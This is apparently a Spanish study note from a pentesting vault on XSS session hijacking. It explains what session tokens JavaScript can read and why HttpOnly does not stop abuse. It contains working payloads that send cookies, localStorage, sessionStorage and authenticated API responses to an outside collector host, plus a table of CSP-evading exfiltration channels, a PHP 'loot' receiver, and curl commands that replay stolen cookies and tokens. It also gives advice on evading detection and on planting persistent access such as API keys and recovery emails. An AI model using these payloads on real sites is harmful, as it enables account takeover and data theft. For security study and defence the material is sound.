---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - XSS
Descripción: "Qué material de sesión se puede robar hoy, por qué HttpOnly no lo cierra, y por qué a menudo conviene usar la sesión en vez de robarla"
Fecha de actualización: 2026-12-11
Nota previa: "[[10 - Phishing]]"
Nota siguiente: "[[12 - Detección y telemetría de XSS]]"
Area: "[[XSS.base|XSS]]"
---
<mark style="background: #ADCCFFA6;">Robar el material de sesión de la víctima permite entrar en su cuenta sin conocer su contraseña</mark>: un `Session Hijacking`. Es el ataque clásico sobre un XSS, y el que más ha cambiado con las defensas modernas — tanto que la decisión importante ya no es *cómo* robarlo, sino *si* robarlo.

# Qué hay que robar en 2026

"La cookie" era la respuesta en 2012. Hoy una sesión se materializa de varias formas y solo algunas son accesibles desde JavaScript:

| Material | ¿Legible por JS? | Dónde buscarlo |
| - | - | - |
| Cookie de sesión sin `HttpOnly` | **Sí** | `document.cookie` |
| Cookie de sesión con `HttpOnly` | <mark style="background: #FF5582A6;">No</mark> | — (pero se puede **usar**, ver abajo) |
| `JWT` / access token en `localStorage` | **Sí** | `localStorage`, patrón habitual en SPAs |
| Token en `sessionStorage` o `IndexedDB` | **Sí** | Ídem |
| Token en memoria (variable JS, patrón BFF) | **Sí**, si lo alcanzas | Variables de closure, estado de React/Redux |
| Refresh token | Depende | <mark style="background: #FFB86CA6;">El premio: permite renovar la sesión indefinidamente</mark> |
| Token `CSRF` | **Sí** | Campo oculto o `meta` del DOM |
| Claves de API, códigos OAuth | **Sí** | DOM, `__NEXT_DATA__`, respuestas de API |

<mark style="background: #8000E1A6;">El objetivo más valioso no es el token de acceso, sino el **refresh token**</mark>: un access token caduca en minutos, un refresh token da acceso durante semanas. Si lo encuentras en `localStorage`, es el hallazgo de la sesión.

```javascript
// Barrido completo del material accesible, de una vez
fetch('https://x.yz/c', {
  method: 'POST',
  body: JSON.stringify({
    origin: location.origin,
    cookie: document.cookie,
    ls: {...localStorage},
    ss: {...sessionStorage}
  })
});
```

# `HttpOnly`: frena el robo, no el abuso

La defensa estándar contra la lectura de cookies es el flag `HttpOnly`: <mark style="background: #ADCCFFA6;">una cookie `HttpOnly` no aparece en `document.cookie`</mark>. En aplicaciones serias la cookie de sesión lo lleva siempre, así que el *cookie stealing* clásico falla.

Pero <mark style="background: #FF5582A6;">`HttpOnly` no reduce la gravedad del XSS</mark>, y es importante no aceptar el argumento contrario cuando un programa intenta rebajar la severidad con él. Aunque no puedas **leer** la cookie, el navegador la adjunta automáticamente a cada petición que lance tu payload, y además puedes **leer la respuesta** porque estás en el mismo origen:

```javascript
// Petición autenticada sin conocer la cookie: el navegador la pone solo
const r = await fetch('/api/me', {credentials: 'include'});
fetch('https://x.yz/c', {method:'POST', body: await r.text()});
```

<mark style="background: #8000E1A6;">No necesitas robar la sesión para usarla</mark>. La diferencia es operativa: en lugar de llevarte el token y actuar desde tu máquina, programas las acciones en JavaScript y se ejecutan en el navegador de la víctima. Esa es la idea que abre la [[00 - Introducción a la explotación XSS avanzada|explotación XSS avanzada]].

> [!info]+ Los prefijos de cookie, un indicador útil al enumerar
> `__Secure-` exige que la cookie se haya marcado `Secure` y venga de HTTPS; `__Host-` exige además que **no** tenga atributo `Domain` y que su `Path` sea `/`, lo que la confina al host exacto y <mark style="background: #FFB8EBA6;">impide que un subdominio la sobrescriba</mark> (bloquea el *cookie tossing*). Ver `__Host-session` en una respuesta te dice que alguien se tomó en serio la configuración de cookies; ver `session` a secas, con `Domain=.target.htb`, te dice lo contrario — y que un XSS o un [[00 - Fundamentos de Subdomain Takeover|takeover]] en cualquier subdominio alcanza la sesión del dominio principal.

# El canal de exfiltración y la CSP

Elegir el canal no es un detalle: cada uno lo gobierna una directiva distinta de la [[04 - Content Security Policy (CSP)|CSP]], y en un objetivo con CSP el que funciona es el que la política olvidó.

| Canal | Código | Directiva que lo bloquea |
| - | - | - |
| `fetch` / `XHR` | `fetch('//x.yz/?c='+d)` | `connect-src` |
| Imagen | `new Image().src='//x.yz/?c='+d` | `img-src` |
| Beacon | `navigator.sendBeacon('//x.yz',d)` | `connect-src` |
| Formulario | `f.action='//x.yz';f.submit()` | `form-action` |
| Navegación | `location='//x.yz/?c='+d` | <mark style="background: #FF5582A6;">Ninguna</mark> (`navigate-to` se retiró de la spec) |
| DNS prefetch | `<link rel=dns-prefetch href=//DATO.x.yz>` | Ninguna directiva de fetch |
| Carga de fuente / estilo | `@import url(//x.yz/?c=...)` | `style-src` / `font-src` |

> [!important]+ La navegación es el canal que sobrevive a casi cualquier CSP
> <mark style="background: #FFB86CA6;">La directiva `navigate-to`, que habría permitido restringir a dónde puede navegar una página, se eliminó de la especificación de CSP</mark>. Eso deja la navegación como el canal de exfiltración que una CSP no puede cortar: `location = '//x.yz/?c=' + document.cookie`. El coste es que es ruidosísimo —la víctima ve cómo su navegador abandona la página— así que en la práctica se usa en un `iframe` oculto o como último recurso. El canal por DNS tiene la misma propiedad (ninguna directiva de fetch lo cubre) y es invisible para el usuario, a cambio de ser [[12 - Detección y telemetría de XSS|lo más visible que existe para el SOC]].

Un receptor que ordene lo que llega:

```php
<?php
if (isset($_GET['c'])) {
    $f = fopen("loot.txt", "a+");
    fputs($f, date('c') . " | {$_SERVER['REMOTE_ADDR']} | " . urldecode($_GET['c']) . "\n");
    fclose($f);
}
http_response_code(204);   // 204: sin cuerpo, no deja rastro visible en la página
?>
```

# Usar el material robado

Con la cookie en la mano, lo más rápido es el editor de almacenamiento del navegador (`Shift+F9` en Firefox, *Application → Cookies* en Chrome): añades nombre y valor, recargas y estás dentro. Para automatizar o para APIs:

```shell-session
$ curl -b 'session=f904f93c949d19d870911bf8b05fe7b2' https://target.htb/admin
$ curl -H 'Authorization: Bearer eyJhbGci...' https://target.htb/api/me
```

# Por qué muchas veces NO conviene robar

Aquí está el razonamiento que separa el laboratorio de un objetivo real. <mark style="background: #FF5582A6;">Una sesión robada puede ser inútil o delatora desde tu máquina</mark>:

- **Vinculación de sesión.** Muchas aplicaciones ligan la sesión a la IP, al `User-Agent` o a una huella de dispositivo. Reutilizar la cookie desde otra IP la invalida y, peor, <mark style="background: #FFB86CA6;">genera una alerta de "sesión usada desde una ubicación nueva"</mark> que avisa a la víctima y al SOC.
- **Vinculación criptográfica.** Con `DPoP` o *token binding*, el token solo vale acompañado de una prueba de posesión de una clave privada que no sale del navegador. El token robado, por sí solo, no autentica nada.
- **Detección.** El robo exige un canal de salida: una petición a un dominio externo con una cookie dentro es exactamente lo que busca un DLP, y el dominio queda en los logs DNS corporativos.

<mark style="background: #8000E1A6;">La alternativa —actuar dentro del navegador de la víctima— no toca ninguno de esos controles</mark>: misma IP, mismo `User-Agent`, misma huella, misma clave de binding, y el tráfico es indistinguible del uso legítimo de la aplicación. Por eso la explotación moderna prefiere el payload que **hace** cosas al payload que **roba** cosas, y por eso el objetivo final suele ser un cambio persistente (añadir un email de recuperación, generar una API key) que sobreviva al cierre de la sesión.

> [!important]+ Lo que conviene llevarse incluso cuando no robas la sesión
> Un cambio persistente vale más que un token volátil. Por orden de durabilidad: <mark style="background: #FF5582A6;">una API key generada, un email o teléfono de recuperación añadido, una clave SSH o un webhook configurado, un usuario invitado con permisos</mark>. Todos sobreviven a que la víctima cambie la contraseña, que es el primer gesto de la respuesta a incidentes. Detalle en [[01 - Ataques desde la sesión de la víctima]].

> [!info]+ El escenario blind
> Cuando el XSS ejecuta en una interfaz que no ves, el robo de sesión es exactamente igual pero no puedes ajustar el payload observando el resultado. Esa variante y su metodología están en [[06 - Blind XSS]].

Con la explotación cubierta, el círculo se cierra por el lado contrario: qué rastro deja todo esto y cómo se detecta. [[12 - Detección y telemetría de XSS]].

> [!info]+ Fuentes de referencia
> - [MDN — `Set-Cookie`: prefijos `__Secure-` y `__Host-`](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie#cookie_prefixes)
> - [PortSwigger — Exploiting XSS to steal cookies](https://portswigger.net/web-security/cross-site-scripting/exploiting#exploiting-cross-site-scripting-to-steal-cookies)
> - [RFC 9449 — OAuth 2.0 Demonstrating Proof of Possession (DPoP)](https://datatracker.ietf.org/doc/html/rfc9449) — por qué un token robado puede no servir.
> - [W3C — CSP Level 3](https://www.w3.org/TR/CSP3/) — directivas de fetch y la ausencia de `navigate-to`.
